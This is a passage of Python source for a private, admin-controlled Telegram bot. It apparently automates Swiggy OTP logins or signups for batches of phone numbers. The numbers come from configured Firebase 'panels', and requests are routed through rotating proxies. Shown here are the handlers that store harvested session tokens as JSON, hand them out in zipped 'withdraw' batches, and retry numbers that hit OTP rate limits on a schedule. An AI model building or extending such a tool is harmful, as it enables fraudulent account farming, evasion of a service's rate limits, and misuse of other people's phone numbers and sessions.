    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    text = (update.message.text or "").strip()
    if text != "📄 Convert to TXT":
        context.user_data.pop("awaiting_txt_convert", None)

    if text == "⏰ Schedule":
        sch_line = f"`{schedule_target_dt.strftime('%Y-%m-%d %H:%M')}`" if schedule_target_dt else "_none_"
        lock_state = "ON" if automation_enabled else "OFF"
        await update.message.reply_text(
            f"⏰ *Schedule & Automation*\n"
            f"Scheduled target: {sch_line}\n"
            f"3h Auto-Lock & Retry: *{lock_state}*\n"
            f"Tracked numbers: *{len(locked_phones)}* · Limit Hits: *{len(limit_hits)}*\n\n"
            f"Choose day or toggle automation:",
            parse_mode="Markdown", reply_markup=schedule_keyboard())
        return
    if text == "📄 Convert to TXT":
        context.user_data.clear()
        context.user_data["awaiting_txt_convert"] = True
        await update.message.reply_text(
            "📄 *Convert Any File to .TXT*\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "कोई भी फाइल (JSON, CSV, LOG, PY, HTML आदि) यहाँ भेजें — मैं उसे `.txt` में बदल कर वापस भेज दूँगा।\n\n"
            "बाहर निकलने के लिए `/cancel` भेजें या कोई दूसरा बटन दबाएँ।",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return
    if text == "🛠 Admin Panel":
        await admin_cmd(update, context)
        return
    if text == "➕ Add Firebase":
        await update.message.reply_text("➕ Send Realtime DB URL(s) — space/newline separated.\nAny format works: `myproject`, `https://x.firebaseio.com`, region URLs, or sref links.", parse_mode="Markdown")
        context.user_data["awaiting_fb_add"] = True; return
    if text == "📋 List Firebase":
        urls = load_firebase_urls()
        if not urls: await update.message.reply_text("📋 None configured."); return
        lines = [f"📋 *{len(urls)} Firebase(s):*", ""] + [f"{i}. `{u}`" for i, u in enumerate(urls, 1)]
        await _send_long_msg(update.message, "\n".join(lines)); return
    if text == "➖ Remove Firebase":
        urls = load_firebase_urls()
        if not urls: await update.message.reply_text("❌ Nothing to remove."); return
        rows = [[InlineKeyboardButton(f"❌ {_short(u)}", callback_data=f"fb_del:{i}")] for i, u in enumerate(urls)]
        rows.append([InlineKeyboardButton("🗑 Remove ALL", callback_data="fb_del_all")])
        await update.message.reply_text("Pick to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if text == "🌐 Proxies":
        plist = proxy_list()
        lines = [f"🌐 *Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
            if len(plist) > 20: lines.append(f"… +{len(plist) - 20} more")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await update.message.reply_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb); return
    if text == "🛑 Stop Batch":
        if not batch_running and (batch_task is None or batch_task.done()):
            await update.message.reply_text("ℹ️ No batch is running.", reply_markup=main_keyboard(uid)); return
        batch_stop_requested = True
        if batch_task is not None and not batch_task.done(): batch_task.cancel()
        await update.message.reply_text("🛑 Batch stop ho gaya.", reply_markup=main_keyboard(uid)); return
    if text == "🚀 Run Batch":
        if batch_running:
            await update.message.reply_text("⏳ Batch already running. Tap *🛑 Stop Batch* to stop.",
                                            parse_mode="Markdown", reply_markup=running_keyboard()); return
        if not load_firebase_urls():
            await update.message.reply_text("❌ Add a Firebase first."); return
        batch_running = True; batch_stop_requested = False
        batch_task = asyncio.create_task(run_batch(context.application, chat_id))
        await update.message.reply_text("🚀 Firebase batch started…\nTap *🛑 Stop Batch* anytime to stop and get report.",
                                        parse_mode="Markdown", reply_markup=running_keyboard()); return
    if text == "✍️ Manual":
        context.user_data.clear(); context.user_data["manual"] = {"step": "phone"}
        await update.message.reply_text(
            "📱 **Step 1 of 2: Enter Mobile Number**\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "Kripya apna **10-digit mobile number** yahan bhejein (jaise: `9876543210`):",
            parse_mode="Markdown"); return
    if text == "📊 Status":
        urls = load_firebase_urls()
        lock_state = "ON" if automation_enabled else "OFF"
        lines = ["📊 *Status*", f"Running    : *{'Yes' if batch_running else 'No'}*",
                 f"Automation : *{lock_state}*",
                 f"Auto-Lock  : *{len(locked_phones)} nums*",
                 f"Limit Hits : *{len(limit_hits)}*",
                 f"FBs        : *{len(urls)}*", f"Sessions   : *{len(active_sessions)}*",
                 f"Proxies    : *{len(PROXY_LIST)}*", f"Stale      : *{len(STALE_NUMBERS)}*"]
        if schedule_target_dt:
            lines.append(f"Schedule   : `{schedule_target_dt.strftime('%Y-%m-%d %H:%M')}`")
        if active_sessions:
            lines.append(""); lines.append("✅ *Logged:*")
            for p in sorted(active_sessions.keys())[:20]: lines.append(f"• `{p}`")
        await _send_long_msg(update.message, "\n".join(lines), reply_markup=main_keyboard(uid)); return
    if text == "📤 Withdraw":
        stock = len(ready_json_files()); context.user_data["await_withdraw"] = True
        await update.message.reply_text(f"📦 Store ready: *{stock}* JSON\nKitne withdraw karne hain? Number bhejo.\n/cancel",
                                        parse_mode="Markdown", reply_markup=main_keyboard(uid)); return
    if text == "🚪 Reset":
        if batch_task is not None and not batch_task.done():
            batch_stop_requested = True; batch_task.cancel()
        batch_running = False; context.user_data.clear(); wiped = wipe_store()
        await update.message.reply_text(
            "✅ *Reset done*\n" f"Used numbers: `{wiped['numbers']}`\n"
            f"Ready JSON: `{wiped['ready']}`\n" f"Withdrawn JSON: `{wiped['withdrawn']}`\n"
            "Sab delete. Numbers dubara use ho sakte hain.",
            parse_mode="Markdown", reply_markup=main_keyboard(uid)); return

async def document_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    if not context.user_data.get("awaiting_txt_convert"):
        await update.message.reply_text(
            "ℹ️ किसी भी फाइल को `.txt` में बदलने के लिए पहले *📄 Convert to TXT* बटन दबाएँ।",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    doc = update.message.document
    if not doc:
        return

    orig_name = doc.file_name or f"file_{int(time.time())}"
    base_name, _ = os.path.splitext(orig_name)
    txt_filename = f"{base_name}.txt"

    status_msg = await update.message.reply_text(f"⏳ `{orig_name}` को `.txt` में कन्वर्ट किया जा रहा है...", parse_mode="Markdown")
    try:
        tg_file = await context.bot.get_file(doc.file_id)
        raw_bytes = await tg_file.download_as_bytearray()
        try:
            decoded_text = raw_bytes.decode("utf-8")
        except UnicodeDecodeError:
            decoded_text = raw_bytes.decode("latin-1", errors="replace")

        out_bio = io.BytesIO(decoded_text.encode("utf-8"))
        out_bio.name = txt_filename
        await update.message.reply_document(
            document=out_bio,
            filename=txt_filename,
            caption=f"✅ Converted: `{orig_name}` ➔ `{txt_filename}`",
            parse_mode="Markdown",
            reply_markup=main_keyboard(uid)
        )
        await status_msg.delete()
    except Exception as e:
        log.warning(f"txt convert error: {e}")
        await status_msg.edit_text(f"❌ कन्वर्ट करने में समस्या आई: `{e}`", parse_mode="Markdown")

async def free_text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global schedule_task, schedule_target_dt
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    txt = (update.message.text or "").strip()
    if context.user_data.get("awaiting_add_admin") and is_admin(uid):
        context.user_data.pop("awaiting_add_admin", None)
        if txt.lower() in ("/cancel", "cancel"):
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        digits = re.sub(r"\D", "", txt)
        if not digits:
            await update.message.reply_text("❌ Invalid User ID."); return
        new_aid = int(digits)
        ADMIN_IDS.add(new_aid); save_admins()
        await update.message.reply_text(
            f"✅ Added Admin: `{new_aid}`\nAll Admins: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_broadcast") and is_admin(uid):
        context.user_data.pop("awaiting_broadcast", None)
        if txt.lower() in ("/cancel", "cancel"):
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        targets = set(ADMIN_IDS) | set(bot_users.keys())
        ok_cnt = 0; fail_cnt = 0
        for tid in targets:
            try: await context.bot.send_message(chat_id=tid, text=txt); ok_cnt += 1
            except Exception: fail_cnt += 1
        await update.message.reply_text(
            f"📢 *Broadcast done!*\nSent: *{ok_cnt}* · Failed: *{fail_cnt}*",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_schedule_time"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_schedule_time", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        day_choice = context.user_data.pop("awaiting_schedule_time")
        target_dt = _parse_schedule_time(day_choice, txt)
        if not target_dt:
            await update.message.reply_text(
                "❌ Invalid time format. Send like `18:30` or `06:30 PM` (or `/cancel`).",
                parse_mode="Markdown")
            context.user_data["awaiting_schedule_time"] = day_choice
            return
        if schedule_task and not schedule_task.done():
            schedule_task.cancel()
        schedule_target_dt = target_dt
        schedule_task = asyncio.create_task(scheduled_job_runner(context.application, chat_id, target_dt))
        await update.message.reply_text(
            f"✅ Scheduled for `{target_dt.strftime('%Y-%m-%d %H:%M')}` (batch starts 3h before).",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_txt_convert"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_txt_convert", None)
            await update.message.reply_text("✅ Convert to TXT मोड बंद कर दिया गया है।", reply_markup=main_keyboard(uid))
            return
        await update.message.reply_text(
            "📎 कृपया कोई **फाइल (Document)** भेजें जिसे आप `.txt` में बदलना चाहते हैं।\n(बंद करने के लिए `/cancel` भेजें)",
            parse_mode="Markdown")
        return

    if context.user_data.get("awaiting_proxy_add"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_proxy_add", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        added, errors = [], []
        for line in txt.splitlines():
            line = line.strip()
            if not line: continue
            ok, msg = proxy_add(line)
            (added if ok else errors).append(msg if ok else f"{line[:40]}: {msg}")
        context.user_data.pop("awaiting_proxy_add", None); plist = proxy_list()
        body = []
        if added:
            body.append(f"✅ *Added {len(added)}:*"); body += [f"• `{mask_proxy(a)}`" for a in added]
        if errors:
            body.append(f"\n❌ *Skipped {len(errors)}:*"); body += [f"• {e}" for e in errors]
        body.append(f"\n🌐 Total proxies: *{len(plist)}*")
        await _send_long_msg(update.message, "\n".join(body), reply_markup=main_keyboard(uid)); return
    if context.user_data.get("await_withdraw"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("await_withdraw", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        digits = re.sub(r"\D", "", txt); stock = len(ready_json_files())
        if not digits: await update.message.reply_text(f"Number bhejo. Stock {stock}."); return
        qty = int(digits)
        if qty < 1 or qty > stock: await update.message.reply_text(f"Stock {stock}. 1 se {stock} tak bhejo."); return
        context.user_data.pop("await_withdraw", None); files = take_json_files(qty)
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as zf:
            for path in files: zf.write(path, arcname=os.path.basename(path))
        bio.seek(0)
        bio.name = f"{uid}_{qty}.zip"
        await update.message.reply_document(document=bio, filename=bio.name,
                                            caption=f"Withdrew {qty}. Left {len(ready_json_files())}."); return
    if context.user_data.get("awaiting_fb_add"):
        context.user_data["awaiting_fb_add"] = False
        added, errors = [], []
        for pl in _collect_panels_from_text(txt):
            try: add_firebase_url(pl); added.append(_normalize_fb_url(pl))
            except Exception: pass
        if not added:
            for c in re.split(r"[\s,]+", txt):
                c = c.strip()
                if not c: continue
                try:
                    url = _normalize_fb_url(c); add_firebase_url(url); added.append(url)
                except ValueError as e: errors.append(f"{c}: {e}")
        msg = []
        if added:
            msg.append("✅ *Added:*"); msg += [f"• `{_short(u)}`" for u in added]
        if errors:
            msg.append("\n❌ *Skipped:*"); msg += [f"• {e}" for e in errors]
        total_urls = load_firebase_urls()
        msg.append(f"\n🔥 Total saved: *{len(total_urls)}*")
        await _send_long_msg(update.message, "\n".join(msg), reply_markup=main_keyboard(uid)); return
    manual = context.user_data.get("manual")
    if manual:
        step = manual.get("step")
        if step == "phone":
            phone = _clean_phone(txt)
            if not phone:
                await update.message.reply_text("❌ **Invalid Number!** Kripya theek 10 अंकों ka mobile number bhejein:", parse_mode="Markdown"); return
            status_msg = await update.message.reply_text(f"⏳ Requesting OTP for `{phone}`...", parse_mode="Markdown")
            res = await request_otp(phone)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **OTP Send Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            manual["phone"] = phone; manual["pending"] = res; manual["step"] = "login_otp"
            context.user_data["manual"] = manual
            await status_msg.edit_text(f"✅ **OTP Sent Successfully!** 🚀\n📱 Number: `{phone}`\n\n💬 Kripya ab apna **OTP code** yahan enter karein:", parse_mode="Markdown"); return
        if step == "login_otp":
            otp = re.sub(r"\D", "", txt)
            if not (4 <= len(otp) <= 8):
                await update.message.reply_text("❌ Valid OTP bhejo."); return
            pending = manual.get("pending") or {}; phone = manual.get("phone") or ""
            status_msg = await update.message.reply_text("⏳ Verifying OTP with Swiggy server...")
            res = await verify_otp(pending, otp, name=SIGNUP_NAME)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **Verification Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            session = res["session"]; _ensure_token(session); txt_json = session_json_text(session)
            await _push_json(context.bot, chat_id, phone, txt_json)
            await status_msg.edit_text(
                f"🎉 **Login Successful!** ✨\n━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📱 Mobile: `{phone}`\n🆔 Customer ID: `{session.get('customerId')}`\n\n"
                f"```json\n{txt_json}\n```", parse_mode="Markdown")
            context.user_data.pop("manual", None); return
    await update.message.reply_text("🤷 Use keyboard buttons.", reply_markup=main_keyboard(uid))

# ─── CALLBACKS ───
async def schedule_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global schedule_task, lock_loop_task, schedule_target_dt, automation_enabled
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    if not is_approved(q.from_user.id):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data in ("sch:today", "sch:tomorrow"):
        day = data.split(":", 1)[1]
        context.user_data["awaiting_schedule_time"] = day
        await _safe_edit(q,
            f"⏰ *{day.title()}* selected.\n\n"
            f"Send target time (e.g. `18:30` or `06:30 PM`).\n"
            f"Batch will start **3 hours before** this time.")
        return
    if data == "sch:toggle":
        automation_enabled = not automation_enabled
        if automation_enabled:
            ensure_auto_lock_loop(context.application, q.message.chat.id)
        else:
            if schedule_task and not schedule_task.done():
                schedule_task.cancel()
            schedule_target_dt = None
            if lock_loop_task and not lock_loop_task.done():
                lock_loop_task.cancel()
        sch_line = f"`{schedule_target_dt.strftime('%Y-%m-%d %H:%M')}`" if schedule_target_dt else "_none_"
        await _safe_edit(q,
            f"⏰ *Schedule & Automation*\n"
            f"Scheduled target: {sch_line}\n"
            f"3h Auto-Lock & Retry: *{'ON' if automation_enabled else 'OFF'}*\n"
            f"Tracked numbers: *{len(locked_phones)}* · Limit Hits: *{len(limit_hits)}*\n\n"
            f"Choose day or toggle automation:",
            reply_markup=schedule_keyboard())
        return
    if data == "sch:limits":
        if not limit_hits:
            await _safe_edit(q, "⏳ *Limit Hits (0)*\n_Abhi koi OTP limit-hit number saved nahi hai._",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Back", callback_data="sch:back")]]))
            return
        lines = [f"⏳ *Limit Hits ({len(limit_hits)})*", ""]
        for ph, info in list(limit_hits.items())[:20]:
            lines.append(f"• `{ph}` | `{_short(info.get('fb_url',''))}`\n   _{info.get('reason','')[:80]}_")
        await _safe_edit(q, "\n".join(lines),
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🧹 Clear Limit Hits", callback_data="sch:limits_clear")],
                [InlineKeyboardButton("◀️ Back", callback_data="sch:back")]]))
        return
    if data == "sch:limits_clear":
        limit_hits.clear(); save_limit_hits()
        await _safe_edit(q, "🧹 *All Limit Hits cleared.*", reply_markup=schedule_keyboard())
        return
    if data == "sch:back":
        sch_line = f"`{schedule_target_dt.strftime('%Y-%m-%d %H:%M')}`" if schedule_target_dt else "_none_"
        await _safe_edit(q,
            f"⏰ *Schedule & Automation*\n"
            f"Scheduled target: {sch_line}\n"
            f"3h Auto-Lock & Retry: *{'ON' if automation_enabled else 'OFF'}*\n"
            f"Tracked numbers: *{len(locked_phones)}* · Limit Hits: *{len(limit_hits)}*\n\n"
            f"Choose day or toggle automation:",
            reply_markup=schedule_keyboard())
        return

async def fb_del_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    if not is_approved(q.from_user.id):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""; urls = load_firebase_urls()
    if data == "fb_del_all": clear_firebase_urls(); await _safe_edit(q, "🗑 All removed."); return
    if data.startswith("fb_del:"):
        try: idx = int(data.split(":", 1)[1])
        except ValueError: await _safe_edit(q, "❌ Invalid."); return
        if 0 <= idx < len(urls):
            removed = urls.pop(idx); save_firebase_urls(urls)
            await _safe_edit(q, f"🗑 Removed `{_short(removed)}`\nRemaining: *{len(urls)}*")

async def proxy_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    if not is_approved(q.from_user.id):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data == "px:add":
        context.user_data["awaiting_proxy_add"] = True
        await _safe_edit(q,
            "📥 Send one or more proxies, one per line:\n"
            "• `http://user:pass@host:port`\n• `socks5://host:port`\n• `host:port`\n• `host:port:user:pass`\n\n"
            "Send `/cancel` to abort."); return
    if data == "px:clear": proxy_clear(); await _safe_edit(q, "🧹 All proxies cleared."); return
    if data == "px:rm":
        plist = proxy_list()
        if not plist: await _safe_edit(q, "No proxies to remove."); return
        rows = []
        for i, p in enumerate(plist[:20]):
            rows.append([InlineKeyboardButton(f"❌ {mask_proxy(p)}", callback_data=f"px:del:{i}")])
        rows.append([InlineKeyboardButton("◀️ Back", callback_data="px:back")])
        await _safe_edit(q, "Pick to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if data.startswith("px:del:"):
        idx = int(data.split(":")[2]); ok, msg = proxy_remove(idx); plist = proxy_list()
        body = (f"🗑 Removed: `{mask_proxy(msg)}`\n" if ok else f"❌ {msg}\n") + f"Remaining: *{len(plist)}*"
        await _safe_edit(q, body); return
    if data == "px:back":
        plist = proxy_list(); lines = [f"🌐 *Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await _safe_edit(q, "\n".join(lines), reply_markup=kb); return

async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    uid = q.from_user.id if q.from_user else 0
    if not is_admin(uid):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data == "adm:close": await _safe_edit(q, "Closed."); return
    if data == "adm:broadcast":
        context.user_data["awaiting_broadcast"] = True
        await _safe_edit(q, "📢 *Broadcast Mode*\nSend the message you want to broadcast to all users (or `/cancel`)."); return
    if data == "adm:add_admin":
        context.user_data["awaiting_add_admin"] = True
        await _safe_edit(q, "➕ *Add Admin*\nSend the Telegram numeric User ID to grant admin access (or `/cancel`)."); return
    if data == "adm:clear_fb":
        await _safe_edit(q, "⚠️ *Clear ALL Firebase URLs?*",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("✅ Yes, clear", callback_data="adm:clear_fb_yes"),
                InlineKeyboardButton("❌ Cancel", callback_data="adm:panel")]])); return
    if data == "adm:clear_fb_yes":
        clear_firebase_urls()
        await _safe_edit(q, "🔥 *All Firebase URLs cleared.*", reply_markup=admin_keyboard()); return
    if data == "adm:panel":
        await _safe_edit(q,
            f"🛠 *Admin Panel*\n"
            f"Admin ID: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`\n"
            f"Users: *{len(bot_users)}* · Locked: *{len(locked_phones)}* · Limit Hits: *{len(limit_hits)}*\n"
            f"Automation: *{'ON' if automation_enabled else 'OFF'}*\n"
            f"Mode: *Private DM Only*",
            reply_markup=admin_keyboard()); return

async def _post_init(app: Application):
    await app.bot.set_my_commands([
        BotCommand("start", "Start bot & open menu"),
        BotCommand("admin", "Admin panel (admin only)"),
    ])
    log.info("Telegram menu commands set: /start, /admin")

# ─── MAIN ───
def main():
    active_sessions.clear()
    load_admins(); load_bot_users(); load_stale(); load_done_phones(); load_proxies_into_memory()
    load_locked_phones(); load_limit_hits()

    def _exc_handler(loop, context):
        msg = context.get("message", "")
        if any(x in msg for x in ("GeneratorExit", "Task was destroyed", "never retrieved")): return
        loop.default_exception_handler(context)
    try:
        loop = asyncio.get_event_loop(); loop.set_exception_handler(_exc_handler)
    except Exception: pass

    app = Application.builder().token(BOT_TOKEN).post_init(_post_init).build()
    app.add_handler(CommandHandler("start", start_cmd, filters=filters.ChatType.PRIVATE))
    app.add_handler(CommandHandler("admin", admin_cmd, filters=filters.ChatType.PRIVATE))
    app.add_handler(MessageHandler(
        filters.ChatType.PRIVATE & filters.Regex(
            r"^(🚀 Run Batch|⏰ Schedule|✍️ Manual|📄 Convert to TXT|📊 Status|"
            r"➕ Add Firebase|📋 List Firebase|➖ Remove Firebase|"
            r"🌐 Proxies|📤 Withdraw|🚪 Reset|🛠 Admin Panel|🛑 Stop Batch)$"),
        button_handler))
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.Document.ALL, document_handler))
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.TEXT & ~filters.COMMAND, free_text_handler))
    app.add_handler(CallbackQueryHandler(schedule_callback, pattern=r"^sch:"))
    app.add_handler(CallbackQueryHandler(fb_del_callback, pattern=r"^fb_del"))
    app.add_handler(CallbackQueryHandler(proxy_callback, pattern=r"^px:"))
    app.add_handler(CallbackQueryHandler(admin_callback, pattern=r"^adm:"))
    log.info(f"🌐 v5 private DM ready · admins={sorted(ADMIN_IDS)} · proxies={len(PROXY_LIST)} · name={SIGNUP_NAME} · sms_wait={int(SMS_WAIT_TIMEOUT)}s")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
